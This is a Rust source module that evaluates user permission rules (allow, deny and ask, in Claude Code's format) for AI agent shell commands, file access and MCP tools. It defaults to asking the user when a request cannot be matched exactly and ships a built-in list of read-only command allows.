//! User permission rules from `~/.mast/settings.json`, in Claude Code's
//! `permissions.{allow,deny,ask}` format. Harnesses describe a request as a
//! [`PermissionRequest`]; this module decides it. Anything it cannot read
//! exactly is `Ask`, never `Allow`.

use crate::EngineError;
use mast_harness::shell_commands::{
    changes_directory, compound_forbidden, default_command_rule, hard_stop, normalize_segment, parse_command,
    runs_other_programs, safe_assignments,
};
use mast_proto::FileAccess;
pub use mast_harness::shell_commands::{git_config_runs_programs, touches_rules_file};
use serde_json::Value;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::SystemTime;

pub use mast_proto::PermissionRequest;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RuleDecision {
    /// The allow rules that covered the request, one per command segment.
    Allow(Vec<String>),
    Deny(String),
    Ask,
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Pattern {
    /// `Bash(git log:*)`: these words, then anything.
    BashPrefix(Vec<String>),
    /// `Bash(npm test)`: exactly these words.
    BashExact(Vec<String>),
    /// `Bash(git * main)`: `*` matches any text.
    BashGlob(String),
    /// `mcp__server`, `mcp__server__*` (tool `None`) or `mcp__server__tool`.
    Mcp {
        server: String,
        tool: Option<String>,
    },
    /// A bare tool name such as `WebSearch`.
    Tool(String),
    /// `Read(path)`, `Edit(path)` or `Write(path)`: a gitignore-style path
    /// pattern, absolute (`//x`), home-relative (`~/x`) or relative to the
    /// working directory.
    File { kind: FileRuleKind, path: String },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum FileRuleKind {
    Read,
    Edit,
    Write,
}

impl FileRuleKind {
    fn name(self) -> &'static str {
        match self {
            Self::Read => "Read",
            Self::Edit => "Edit",
            Self::Write => "Write",
        }
    }

    /// Claude's semantics: `Edit` covers every change, `Write` new content.
    fn covers(self, access: FileAccess) -> bool {
        match self {
            Self::Read => access == FileAccess::Read,
            Self::Edit => access != FileAccess::Read,
            Self::Write => access == FileAccess::Write,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Rule {
    text: String,
    pattern: Pattern,
}

/// One parsed settings file.
#[derive(Debug, Clone, Default)]
pub struct RuleSet {
    allow: Vec<Rule>,
    deny: Vec<Rule>,
    ask: Vec<Rule>,
    aliases: Vec<(String, String)>,
    /// Rules this version cannot evaluate, kept for the settings page.
    pub unsupported: Vec<String>,
    /// Tools named by a deny or ask rule Mast can't evaluate; requests for
    /// them always ask rather than risk skipping the rule.
    guarded_tools: Vec<String>,
    /// Why the file could not be used, if it exists but failed to parse.
    pub error: Option<String>,
    /// `"mastDefaultAllows": false` turns off Mast's built-in allows
    /// ([`default_command_rule`], [`MAST_MCP_SERVERS`]).
    pub defaults_off: bool,
}

/// Appended to a built-in allow's rule text wherever it is reported, so the
/// approval history and the audit can tell it from a rule in the file.
pub const DEFAULT_RULE_MARK: &str = " (Mast default)";

/// Mast's own per-chat MCP server. Its tools act only through Mast, under the
/// chat's own grant, so Rules mode never asks for them (Codex already
/// auto-approves `mast-agent`). `mast-local` and `mast-desktop` are the
/// user's own `mast mcp` entries with no per-chat grant, so the parent-mode,
/// approval-posture and chat-reach checks don't apply to them: they still ask.
pub const MAST_MCP_SERVERS: [&str; 1] = ["mast-agent"];

/// The rule texts of every built-in allow, for the settings page and docs.
pub const DEFAULT_ALLOW_RULES: &[&str] = &[
    "mcp__mast-agent",
    "Bash(ls:*)",
    "Bash(cat:*)",
    "Bash(head:*)",
    "Bash(tail:*)",
    "Bash(wc:*)",
    "Bash(ps:*)",
    "Bash(grep:*)",
    "Bash(rg:*)",
    "Bash(find:*)",
    "Bash(sed -n:*)",
    "Bash(git status:*)",
    "Bash(git log:*)",
    "Bash(git diff:*)",
    "Bash(git show:*)",
    "Bash(git branch:*)",
    "Bash(git rev-parse:*)",
    "Bash(git ls-files:*)",
    "Bash(git merge-base:*)",
    "Bash(git rev-list:*)",
    "Bash(git cat-file:*)",
    "Bash(git describe:*)",
    "Bash(git blame:*)",
    "Bash(git shortlog:*)",
    "Bash(git grep:*)",
    "Bash(git worktree list:*)",
    "Bash(git stash list:*)",
    "Bash(git remote:*)",
    "Bash(git tag -l:*)",
    "Bash(gh run view:*)",
    "Bash(gh run list:*)",
    "Bash(aws * describe-*)",
    "Bash(aws * get-*)",
    "Bash(sort:*)",
    "Bash(cut:*)",
    "Bash(tr:*)",
    "Bash(nl:*)",
    "Bash(jq:*)",
    "Bash(date:*)",
    "Bash(echo:*)",
    "Bash(printf:*)",
    "Bash(pwd:*)",
    "Bash(which:*)",
    "Bash(basename:*)",
    "Bash(dirname:*)",
    "Bash(realpath:*)",
    "Bash(readlink:*)",
    "Bash(stat:*)",
    "Bash(file:*)",
    "Bash(du:*)",
    "Bash(df:*)",
    "Bash(diff:*)",
    "Bash(cd:*)",
    "Read(<workspace>/**)",
];

/// Whether every rule that allowed a request is a built-in one.
pub fn only_default_rules(matched: &[String]) -> bool {
    !matched.is_empty() && matched.iter().all(|r| r.ends_with(DEFAULT_RULE_MARK))
}

impl RuleSet {
    pub fn parse(text: &str) -> Self {
        let value: Value = match serde_json::from_str(text) {
            Ok(value) => value,
            Err(err) => {
                return Self {
                    error: Some(format!("Invalid JSON: {err}")),
                    ..Self::default()
                };
            }
        };
        let mut set = Self::default();
        let permissions = value.get("permissions");
        for (key, list) in [
            ("allow", &mut set.allow),
            ("deny", &mut set.deny),
            ("ask", &mut set.ask),
        ] {
            for text in permissions
                .and_then(|p| p.get(key))
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(Value::as_str)
            {
                match parse_rule(text) {
                    Some(pattern) => list.push(Rule {
                        text: text.to_owned(),
                        pattern,
                    }),
                    None => {
                        if key != "allow" {
                            let tool = text.split('(').next().unwrap_or(text).trim();
                            set.guarded_tools.push(tool.to_owned());
                        }
                        set.unsupported.push(text.to_owned());
                    }
                }
            }
        }
        set.defaults_off = value.get("mastDefaultAllows") == Some(&Value::Bool(false));
        if let Some(map) = value.get("mcpServerAliases").and_then(Value::as_object) {
            for (name, canonical) in map {
                if let Some(canonical) = canonical.as_str() {
                    set.aliases
                        .push((name.to_owned(), server_key(canonical, &[])));
                }
            }
        }
        set
    }

    pub fn allow_rules(&self) -> Vec<String> {
        self.allow.iter().map(|r| r.text.clone()).collect()
    }
    pub fn deny_rules(&self) -> Vec<String> {
        self.deny.iter().map(|r| r.text.clone()).collect()
    }
    pub fn ask_rules(&self) -> Vec<String> {
        self.ask.iter().map(|r| r.text.clone()).collect()
    }

    /// Deny beats ask, ask beats allow, and a command needs an allow rule for
    /// every segment.
    /// [`Self::decide_in`] with no working directory: the git defaults,
    /// which need the repository's config checked, ask.
    pub fn decide(&self, request: &PermissionRequest) -> RuleDecision {
        self.decide_full(request, None, &|| false)
    }

    /// Decide a request that runs in `cwd`. The git defaults apply only when
    /// the effective git config there runs no program ([`git_config_runs_programs`]),
    /// and relative path rules and the workspace read default resolve against it.
    pub fn decide_in(&self, request: &PermissionRequest, cwd: Option<&Path>) -> RuleDecision {
        self.decide_full(request, cwd, &|| cwd.is_some_and(|cwd| !git_config_runs_programs(cwd, &[])))
    }

    #[cfg(test)]
    fn decide_with(&self, request: &PermissionRequest, git_safe: &dyn Fn() -> bool) -> RuleDecision {
        self.decide_full(request, None, git_safe)
    }

    fn decide_full(
        &self,
        request: &PermissionRequest,
        cwd: Option<&Path>,
        git_safe: &dyn Fn() -> bool,
    ) -> RuleDecision {
        if self.error.is_some() {
            return RuleDecision::Ask;
        }
        let tool_name;
        let file_tools: Vec<&str>;
        let tools: &[&str] = match request {
            PermissionRequest::Command { .. } => &["Bash"],
            PermissionRequest::Tool { name } => {
                tool_name = name.as_str();
                std::slice::from_ref(&tool_name)
            }
            PermissionRequest::File { .. } => {
                let Some(entries) = request.file_entries() else {
                    return RuleDecision::Ask;
                };
                let mut names = Vec::new();
                if entries.iter().any(|(_, access)| *access == FileAccess::Read) {
                    names.push("Read");
                }
                if entries.iter().any(|(_, access)| *access != FileAccess::Read) {
                    names.extend(["Edit", "Write"]);
                }
                file_tools = names;
                &file_tools
            }
            _ => &[],
        };
        if tools.iter().any(|t| self.guarded_tools.iter().any(|g| g == t)) {
            return RuleDecision::Ask;
        }
        // Claude's file tools arrive without their path, so a path rule that
        // denies or asks can't be checked against them: they ask.
        if let PermissionRequest::Tool { name } = request {
            let access = match name.as_str() {
                "Read" | "Glob" | "Grep" | "LS" => Some(FileAccess::Read),
                "Edit" | "MultiEdit" | "NotebookEdit" => Some(FileAccess::Edit),
                "Write" => Some(FileAccess::Write),
                _ => None,
            };
            if access.is_some_and(|access| {
                self.deny.iter().chain(&self.ask).any(|r| {
                    matches!(r.pattern, Pattern::File { kind, .. } if kind.covers(access))
                })
            }) {
                return RuleDecision::Ask;
            }
        }
        match request {
            PermissionRequest::Command { command } => self.decide_command(command, git_safe),
            PermissionRequest::File { .. } => match request.file_entries() {
                Some(entries) => self.decide_file(&entries, cwd),
                None => RuleDecision::Ask,
            },
            PermissionRequest::McpTool { server, tool } => {
                let hit = |rules: &[Rule]| {
                    rules
                        .iter()
                        .find(|r| self.matches_mcp(&r.pattern, server, tool))
                        .map(|r| r.text.clone())
                };
                if let Some(rule) = hit(&self.deny) {
                    return RuleDecision::Deny(rule);
                }
                if hit(&self.ask).is_some() {
                    return RuleDecision::Ask;
                }
                if let Some(rule) = hit(&self.allow) {
                    return RuleDecision::Allow(vec![rule]);
                }
                // Exact names only: a look-alike (`mast_local` in a project
                // .mcp.json, a "Mast Agent" connector, a plugin server) is
                // not Mast's own server and still asks.
                match MAST_MCP_SERVERS.iter().find(|s| **s == server.as_str()) {
                    Some(own) if !self.defaults_off => {
                        RuleDecision::Allow(vec![format!("mcp__{own}{DEFAULT_RULE_MARK}")])
                    }
                    _ => RuleDecision::Ask,
                }
            }
            PermissionRequest::Tool { name } | PermissionRequest::McpToolJoined { name } => {
                let joined = matches!(request, PermissionRequest::McpToolJoined { .. });
                let hit = |rules: &[Rule]| {
                    rules
                        .iter()
                        .find(|r| {
                            if joined {
                                self.matches_joined(&r.pattern, name)
                            } else {
                                r.pattern == Pattern::Tool(name.clone())
                            }
                        })
                        .map(|r| r.text.clone())
                };
                if let Some(rule) = hit(&self.deny) {
                    return RuleDecision::Deny(rule);
                }
                if hit(&self.ask).is_some() {
                    return RuleDecision::Ask;
                }
                hit(&self.allow).map_or(RuleDecision::Ask, |r| RuleDecision::Allow(vec![r]))
            }
        }
    }

    fn decide_command(&self, command: &Value, git_safe: &dyn Fn() -> bool) -> RuleDecision {
        let Some(segments) = parse_command(command) else {
            // A deny rule on the whole text still applies to unparseable scripts.
            return self
                .deny
                .iter()
                .find(|r| command_text(command).is_some_and(|t| text_matches(&r.pattern, &t)))
                .map_or(RuleDecision::Ask, |r| RuleDecision::Deny(r.text.clone()));
        };
        let mut words = Vec::new();
        for segment in &segments {
            let Some((assignments, argv)) = normalize_segment(segment) else {
                return RuleDecision::Ask;
            };
            if let Some(rule) = self.deny.iter().find(|r| argv_matches(&r.pattern, &argv)) {
                return RuleDecision::Deny(rule.text.clone());
            }
            words.push((assignments, argv));
        }
        let mut allowed = Vec::new();
        // The repository's config is read once, and only if a git default is needed.
        let git_checked = std::cell::OnceCell::new();
        // After a `cd`, `git` runs somewhere other than the directory Mast probed,
        // so the git defaults no longer apply (an allow rule of the user's still does).
        let mut moved = false;
        let compound = words.len() > 1;
        for (assignments, argv) in &words {
            if !safe_assignments(assignments) || hard_stop(argv) {
                return RuleDecision::Ask;
            }
            // Interpreters, network clients and history-rewriting git never
            // run inside a compound, even when a rule allows them alone.
            if compound && compound_forbidden(argv).is_some() {
                return RuleDecision::Ask;
            }
            // `git -C x push` must not slip past a `git push` deny rule.
            if self
                .ask
                .iter()
                .chain(&self.deny)
                .any(|r| argv_matches(&r.pattern, argv) || near_miss(&r.pattern, argv))
            {
                return RuleDecision::Ask;
            }
            match self.allow.iter().find(|r| argv_matches(&r.pattern, argv)) {
                Some(rule) => allowed.push(rule.text.clone()),
                None => match default_command_rule(argv)
                    .filter(|_| !self.defaults_off)
                    .filter(|rule| !rule.starts_with("Bash(git ") || (!moved && *git_checked.get_or_init(git_safe)))
                {
                    Some(rule) => allowed.push(format!("{rule}{DEFAULT_RULE_MARK}")),
                    None => return RuleDecision::Ask,
                },
            }
            moved |= changes_directory(argv);
        }
        if allowed.is_empty() {
            return RuleDecision::Ask;
        }
        allowed.dedup();
        RuleDecision::Allow(allowed)
    }

    /// Deny beats ask beats allow; every path needs an allow for its own
    /// access, so a `Read(...)` deny applies to a path that is only read even
    /// when another path in the same request is written. Reads of paths that
    /// resolve (symlinks followed) into the working directory or a worktree
    /// of its repository are a built-in allow; a path that can't be resolved
    /// asks.
    fn decide_file(&self, entries: &[(&str, FileAccess)], cwd: Option<&Path>) -> RuleDecision {
        let Some(resolved) = entries
            .iter()
            .map(|(p, access)| resolve_path(p, cwd).map(|p| (p, *access)))
            .collect::<Option<Vec<_>>>()
            .filter(|p| !p.is_empty())
        else {
            return RuleDecision::Ask;
        };
        if resolved.iter().any(|(p, _)| touches_rules_file(&p.to_string_lossy())) {
            return RuleDecision::Ask;
        }
        let hit = |rules: &[Rule], path: &Path, access: FileAccess, unknown: bool| {
            rules
                .iter()
                .find(|r| file_rule_matches(&r.pattern, access, path, cwd, unknown))
                .map(|r| r.text.clone())
        };
        for (path, access) in &resolved {
            if let Some(rule) = hit(&self.deny, path, *access, true) {
                return RuleDecision::Deny(rule);
            }
        }
        if resolved.iter().any(|(path, access)| hit(&self.ask, path, *access, true).is_some()) {
            return RuleDecision::Ask;
        }
        let mut allowed = Vec::new();
        let mut uncovered = Vec::new();
        for (path, access) in &resolved {
            match hit(&self.allow, path, *access, false) {
                Some(rule) => allowed.push(rule),
                None => uncovered.push((path, *access)),
            }
        }
        if !uncovered.is_empty() {
            let default_read = !self.defaults_off
                && uncovered.iter().all(|(_, access)| *access == FileAccess::Read)
                && cwd.is_some_and(|cwd| {
                    let roots = workspace_roots(cwd);
                    uncovered.iter().all(|(p, _)| roots.iter().any(|root| p.starts_with(root)))
                });
            if !default_read {
                return RuleDecision::Ask;
            }
            allowed.push(format!("Read(<workspace>/**){DEFAULT_RULE_MARK}"));
        }
        allowed.sort();
        allowed.dedup();
        RuleDecision::Allow(allowed)
    }

    fn matches_mcp(&self, pattern: &Pattern, server: &str, tool: &str) -> bool {
        let Pattern::Mcp {
            server: rule_server,
            tool: rule_tool,
        } = pattern
        else {
            return false;
        };
        server_key(rule_server, &self.aliases) == server_key(server, &self.aliases)
            && rule_tool.as_deref().is_none_or(|t| t == tool)
    }

    /// OpenCode names an MCP tool `<server>_<tool>` with other characters
    /// replaced by `_`, so compare in that form.
    fn matches_joined(&self, pattern: &Pattern, name: &str) -> bool {
        let Pattern::Mcp { server, tool } = pattern else {
            return false;
        };
        let fold = |s: &str| {
            s.chars()
                .map(|c| {
                    if c.is_ascii_alphanumeric() {
                        c.to_ascii_lowercase()
                    } else {
                        '_'
                    }
                })
                .collect::<String>()
        };
        let server = fold(&server_key(server, &self.aliases));
        let name = fold(name);
        match tool {
            Some(tool) => name == format!("{server}_{}", fold(tool)),
            // `notion_x` could be server `notion` or `notion_x`; never guess.
            None => false,
        }
    }
}

/// Names one MCP server the way every provider spells it: Claude's
/// `claude_ai_Notion` and `plugin_engineering_notion` and Codex's `notion`
/// all become `notion`. Explicit aliases win.
fn server_key(name: &str, aliases: &[(String, String)]) -> String {
    if let Some((_, canonical)) = aliases.iter().find(|(alias, _)| alias == name) {
        return canonical.clone();
    }
    let lower = name.to_ascii_lowercase().replace([' ', '-'], "_");
    let stripped = lower.strip_prefix("claude_ai_").unwrap_or(&lower);
    let stripped = stripped
        .strip_prefix("plugin_")
        .and_then(|rest| rest.split_once('_').map(|(_, server)| server))
        .unwrap_or(stripped);
    stripped.to_owned()
}

fn parse_rule(text: &str) -> Option<Pattern> {
    let text = text.trim();
    if let Some(inner) = text.strip_prefix("Bash(").and_then(|t| t.strip_suffix(')')) {
        let inner = inner.trim();
        if inner.is_empty() {
            return None;
        }
        if let Some(prefix) = inner.strip_suffix(":*") {
            let words = shell_words::split(prefix).ok()?;
            return (!words.is_empty()).then_some(Pattern::BashPrefix(words));
        }
        if inner.contains('*') {
            return Some(Pattern::BashGlob(inner.to_owned()));
        }
        let words = shell_words::split(inner).ok()?;
        return (!words.is_empty()).then_some(Pattern::BashExact(words));
    }
    if text == "Bash" {
        return None;
    }
    if let Some(rest) = text.strip_prefix("mcp__") {
        let (server, tool) = match rest.split_once("__") {
            Some((server, "*")) => (server, None),
            Some((server, tool)) if !tool.is_empty() => (server, Some(tool.to_owned())),
            Some(_) => return None,
            None => (rest, None),
        };
        return (!server.is_empty()).then(|| Pattern::Mcp {
            server: server.to_owned(),
            tool,
        });
    }
    for kind in [FileRuleKind::Read, FileRuleKind::Edit, FileRuleKind::Write] {
        if let Some(inner) = text
            .strip_prefix(kind.name())
            .and_then(|t| t.strip_prefix('('))
            .and_then(|t| t.strip_suffix(')'))
        {
            let path = inner.trim();
            // A single leading `/` is relative to the settings file in
            // Claude Code; Mast doesn't guess which file that was.
            if path.is_empty() || (path.starts_with('/') && !path.starts_with("//")) {
                return None;
            }
            return Some(Pattern::File { kind, path: path.to_owned() });
        }
    }
    // `WebFetch(domain:x)` and other argument rules need the provider's own
    // matcher; only Claude's CLI can apply them.
    if text.contains('(') || text.is_empty() {
        return None;
    }
    text.chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '_')
        .then(|| Pattern::Tool(text.to_owned()))
}

/// The canonical form of a request path: symlinks resolved as far as the
/// path exists and `.`/`..` applied where the operating system would apply
/// them. `None` (the request asks) for a relative path with no working
/// directory, a dangling symlink, `..` after a missing part, or a path that
/// can't be inspected.
fn resolve_path(path: &str, cwd: Option<&Path>) -> Option<PathBuf> {
    use std::path::Component;
    let path = Path::new(path);
    let joined = if path.is_absolute() {
        path.to_path_buf()
    } else {
        cwd?.join(path)
    };
    if !joined.is_absolute() {
        return None;
    }
    // Walk the path one part at a time, resolving symlinks while the path
    // exists, so `..` steps out of where a symlink really points, as the
    // operating system does. Past the first missing part, nothing can be a
    // symlink, so the rest is appended as is (a new file under a symlinked
    // directory lands where the write would).
    let mut out = PathBuf::new();
    let mut exists = true;
    for part in joined.components() {
        match part {
            Component::RootDir | Component::Prefix(_) => out.push(part.as_os_str()),
            Component::CurDir => {}
            Component::ParentDir => {
                // `missing/..` fails on disk; don't guess where it lands.
                if !exists || !out.pop() {
                    return None;
                }
            }
            Component::Normal(name) => {
                out.push(name);
                if exists {
                    match std::fs::canonicalize(&out) {
                        Ok(real) => out = real,
                        Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
                            // A dangling symlink: a write follows it somewhere
                            // this can't see.
                            if std::fs::symlink_metadata(&out).is_ok() {
                                return None;
                            }
                            exists = false;
                        }
                        Err(_) => return None,
                    }
                }
            }
        }
    }
    Some(out)
}

/// The working directory, its repository's top level and every worktree of
/// that repository, canonicalized.
fn workspace_roots(cwd: &Path) -> Vec<PathBuf> {
    let mut roots: Vec<PathBuf> = std::fs::canonicalize(cwd).ok().into_iter().collect();
    let output = mast_harness::git_command()
        .arg("-C")
        .arg(cwd)
        .args(["worktree", "list", "--porcelain"])
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output();
    if let Ok(output) = output
        && output.status.success()
    {
        for line in String::from_utf8_lossy(&output.stdout).lines() {
            if let Some(path) = line.strip_prefix("worktree ")
                && let Ok(path) = std::fs::canonicalize(path)
            {
                roots.push(path);
            }
        }
    }
    roots
}

/// Whether a `Read`/`Edit`/`Write` rule (or a bare `Read`/`Edit`/`Write`
/// tool rule) covers `access` on `path`. A relative pattern with no working
/// directory matches only when `unknown` (deny and ask rules stay safe).
fn file_rule_matches(pattern: &Pattern, access: FileAccess, path: &Path, cwd: Option<&Path>, unknown: bool) -> bool {
    let (kind, glob) = match pattern {
        Pattern::File { kind, path } => (*kind, path.as_str()),
        Pattern::Tool(name) => {
            return [FileRuleKind::Read, FileRuleKind::Edit, FileRuleKind::Write]
                .iter()
                .any(|k| k.name() == name && k.covers(access));
        }
        _ => return false,
    };
    if !kind.covers(access) {
        return false;
    }
    let base = if let Some(rest) = glob.strip_prefix("//") {
        format!("/{rest}")
    } else if let Some(rest) = glob.strip_prefix("~/") {
        format!("{}/{rest}", crate::repos::home_dir().display())
    } else {
        let Some(cwd) = cwd.and_then(|c| std::fs::canonicalize(c).ok()) else {
            return unknown;
        };
        let rest = glob.strip_prefix("./").unwrap_or(glob);
        // gitignore: a pattern with no slash matches at any depth.
        let rest = if rest.contains('/') { rest.to_owned() } else { format!("**/{rest}") };
        format!("{}/{rest}", cwd.display())
    };
    path_glob_matches(&base, &path.to_string_lossy())
}

/// `**` crosses directories, `*` and `?` don't. A pattern with no wildcard
/// also covers everything below it.
fn path_glob_matches(glob: &str, path: &str) -> bool {
    let glob = glob.trim_end_matches('/');
    if !glob.contains(['*', '?']) {
        return path == glob || path.starts_with(&format!("{glob}/"));
    }
    let mut pattern = String::from("^");
    let mut rest = glob;
    while !rest.is_empty() {
        if let Some(after) = rest.strip_prefix("**/") {
            pattern.push_str("(?:.*/)?");
            rest = after;
        } else if let Some(after) = rest.strip_prefix("**") {
            pattern.push_str(".*");
            rest = after;
        } else if let Some(after) = rest.strip_prefix('*') {
            pattern.push_str("[^/]*");
            rest = after;
        } else if let Some(after) = rest.strip_prefix('?') {
            pattern.push_str("[^/]");
            rest = after;
        } else {
            let c = rest.chars().next().expect("non-empty");
            pattern.push_str(&regex::escape(&c.to_string()));
            rest = &rest[c.len_utf8()..];
        }
    }
    pattern.push('$');
    regex::Regex::new(&pattern).is_ok_and(|re| re.is_match(path))
}

fn argv_matches(pattern: &Pattern, argv: &[String]) -> bool {
    match pattern {
        Pattern::BashPrefix(words) => argv.starts_with(words),
        Pattern::BashExact(words) => argv == words.as_slice(),
        Pattern::BashGlob(glob) => glob_matches(glob, &shell_words::join(argv)),
        _ => false,
    }
}

/// The rule's program with its other words appearing in order, possibly
/// separated by options (`git -C x push` against `git push`).
fn near_miss(pattern: &Pattern, argv: &[String]) -> bool {
    let words = match pattern {
        Pattern::BashPrefix(words) | Pattern::BashExact(words) => words,
        _ => return false,
    };
    if words.first() != argv.first() {
        return false;
    }
    let mut rest = argv.iter().skip(1);
    words.iter().skip(1).all(|word| rest.any(|arg| arg == word))
}

fn text_matches(pattern: &Pattern, text: &str) -> bool {
    match pattern {
        Pattern::BashPrefix(words) => {
            let prefix = shell_words::join(words);
            text == prefix || text.starts_with(&format!("{prefix} "))
        }
        Pattern::BashExact(words) => text == shell_words::join(words),
        Pattern::BashGlob(glob) => glob_matches(glob, text),
        _ => false,
    }
}

fn glob_matches(glob: &str, text: &str) -> bool {
    let pattern = glob
        .split('*')
        .map(regex::escape)
        .collect::<Vec<_>>()
        .join(".*");
    regex::Regex::new(&format!("^{pattern}$")).is_ok_and(|re| re.is_match(text))
}

fn command_text(command: &Value) -> Option<String> {
    match command {
        Value::String(s) => Some(s.clone()),
        Value::Array(parts) => parts
            .iter()
            .map(|p| p.as_str().map(str::to_owned))
            .collect::<Option<Vec<_>>>()
            .map(shell_words::join),
        _ => None,
    }
}

/// Every Always allow option for a request: the narrow suggestion first and,
/// for an MCP tool, the whole server (`mcp__notion`) as well.
/// Suggestions are made against `rules`, the effective rules, in `cwd`, the
/// directory the request was decided in, as [`rule_covers`] later checks them.
pub fn suggest_rules(request: &PermissionRequest, rules: &RuleSet, cwd: Option<&Path>) -> Vec<String> {
    let mut suggestions: Vec<String> = suggest_rule_in(request, rules, cwd).into_iter().collect();
    if let PermissionRequest::McpTool { server, .. } = request
        && !server.contains("__")
    {
        suggestions.push(format!("mcp__{server}"));
    }
    suggestions
}

/// [`suggest_rule_in`] with no rules of the user's and no working directory.
#[cfg(test)]
fn suggest_rule(request: &PermissionRequest) -> Option<String> {
    suggest_rule_in(request, &RuleSet::default(), None)
}

/// Suggest an allow rule for Always allow. Commands get the program plus its
/// first subcommand word; MCP tools get the exact tool; file requests get
/// their directory. A compound command gets the one rule its segments still
/// need beyond the user's `rules` and the read-only defaults in `cwd`, when
/// one rule is enough and no segment is one a compound never runs.
pub fn suggest_rule_in(request: &PermissionRequest, rules: &RuleSet, cwd: Option<&Path>) -> Option<String> {
    match request {
        PermissionRequest::McpTool { server, tool } => Some(format!("mcp__{server}__{tool}")),
        PermissionRequest::Tool { name } => Some(name.clone()),
        // The joined name can't be split into server and tool safely.
        PermissionRequest::McpToolJoined { .. } => None,
        // One rule can't cover a request that reads some paths and changes
        // others (`Edit` doesn't cover reads), so a mixed one gets none.
        PermissionRequest::File { access, paths, path_access } => {
            if path_access.contains(&FileAccess::Read) && path_access.iter().any(|a| *a != FileAccess::Read) {
                None
            } else {
                suggest_file_rule(*access, paths)
            }
        }
        PermissionRequest::Command { command } => {
            let segments = parse_command(command)?;
            let mut words = Vec::new();
            for segment in &segments {
                let (assignments, argv) = normalize_segment(segment)?;
                if !safe_assignments(&assignments) || hard_stop(&argv) {
                    return None;
                }
                if segments.len() > 1 && compound_forbidden(&argv).is_some() {
                    return None;
                }
                words.push(argv);
            }
            if let [argv] = words.as_slice() {
                return segment_rule(argv);
            }
            // A segment the user's allows or a non-git default cover needs
            // nothing; a git default depends on the repository, so its rule
            // is a candidate too. The first candidate that alone makes the
            // whole command allowed, decided exactly as Always allow will
            // check it, is the suggestion.
            let mut candidates: Vec<String> = Vec::new();
            for argv in &words {
                let user_allowed = rules.allow.iter().any(|r| argv_matches(&r.pattern, argv));
                let default = default_command_rule(argv).filter(|_| !rules.defaults_off);
                if user_allowed || default.is_some_and(|rule| !rule.starts_with("Bash(git ")) {
                    continue;
                }
                let rule = segment_rule(argv)?;
                if !candidates.contains(&rule) {
                    candidates.push(rule);
                }
            }
            candidates
                .into_iter()
                .find(|rule| rule_covers(rule, request, rules, cwd) == Ok(true))
        }
    }
}

/// The rule for one simple command.
fn segment_rule(argv: &[String]) -> Option<String> {
    let program = Path::new(&argv[0])
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("");
    if runs_other_programs(program) {
        return None;
    }
    // `git -C x status` would widen to all of git; offer just this command.
    if argv.get(1).is_some_and(|w| w.starts_with('-')) {
        return Some(format!("Bash({})", shell_words::join(argv)));
    }
    let mut prefix = vec![argv[0].clone()];
    if let Some(sub) = argv.get(1).filter(|w| {
        !w.starts_with('-') && w.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
    }) {
        prefix.push(sub.clone());
    }
    Some(format!("Bash({}:*)", shell_words::join(prefix)))
}

/// `Read(//dir/**)` or `Edit(//dir/**)` for the deepest directory holding
/// every path. Never the file system root or the home directory itself.
fn suggest_file_rule(access: FileAccess, paths: &[String]) -> Option<String> {
    let mut common: Option<PathBuf> = None;
    for path in paths {
        let path = Path::new(path);
        if !path.is_absolute() || path.components().any(|c| matches!(c, std::path::Component::ParentDir)) {
            return None;
        }
        let dir = path.parent()?.to_path_buf();
        common = Some(match common {
            None => dir,
            Some(prev) => prev
                .ancestors()
                .find(|a| dir.starts_with(a))
                .map(Path::to_path_buf)?,
        });
    }
    let dir = common?;
    if dir.parent().is_none() || dir == crate::repos::home_dir() {
        return None;
    }
    let text = dir.to_str()?;
    if text.contains(['*', '?', '(', ')']) || touches_rules_file(text) {
        return None;
    }
    let kind = if access == FileAccess::Read { "Read" } else { "Edit" };
    Some(format!("{kind}(/{text}/**)"))
}

/// Validate a rule typed in the Always allow editor and say whether it covers
/// the request: added to `rules`, the effective rules, it allows the request
/// in `cwd`, where the original request was decided (relative path rules and
/// the git defaults depend on it), and those rules alone do not.
pub fn rule_covers(
    rule: &str,
    request: &PermissionRequest,
    rules: &RuleSet,
    cwd: Option<&Path>,
) -> Result<bool, String> {
    let Some(pattern) = parse_rule(rule) else {
        return Err(
            "Mast can't check this kind of rule. Use Bash(...), Read(//path/**), Edit(//path/**), mcp__server__tool or a tool name."
                .into(),
        );
    };
    // The rule must be what allows the request: with the user's rules and
    // Mast's defaults it allows (a compound like `cargo test | tail` leans on
    // the defaults for `tail`, or on an allow already saved), and they alone
    // do not.
    let mut with_rule = rules.clone();
    with_rule.allow.push(Rule { text: rule.to_owned(), pattern });
    let allowed = |set: &RuleSet| matches!(set.decide_in(request, cwd), RuleDecision::Allow(_));
    Ok(allowed(&with_rule) && !allowed(rules))
}

/// The settings file, re-read whenever it changes on disk.
pub struct PermissionRules {
    path: PathBuf,
    #[allow(clippy::type_complexity)] // inline type kept as is; an alias only adds churn
    cache: Mutex<Option<(Option<SystemTime>, u64, Arc<RuleSet>)>>,
    write: Mutex<()>,
}

impl PermissionRules {
    pub fn new(path: PathBuf) -> Self {
        Self {
            path,
            cache: Mutex::new(None),
            write: Mutex::new(()),
        }
    }

    pub fn default_path() -> PathBuf {
        crate::repos::home_dir().join(".mast").join("settings.json")
    }

    pub fn path(&self) -> &Path {
        &self.path
    }

    pub fn current(&self) -> Arc<RuleSet> {
        let meta = std::fs::metadata(&self.path).ok();
        let stamp = meta.as_ref().and_then(|m| m.modified().ok());
        let len = meta.as_ref().map_or(0, |m| m.len());
        let mut cache = self.cache.lock().unwrap_or_else(|e| e.into_inner());
        if let Some((cached_stamp, cached_len, set)) = cache.as_ref()
            && *cached_stamp == stamp && *cached_len == len {
            return set.clone();
        }
        let set = Arc::new(match std::fs::read_to_string(&self.path) {
            Ok(text) => RuleSet::parse(&text),
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => RuleSet::default(),
            Err(err) => RuleSet {
                error: Some(format!("Can't read {}: {err}", self.path.display())),
                ..RuleSet::default()
            },
        });
        *cache = Some((stamp, len, set.clone()));
        set
    }

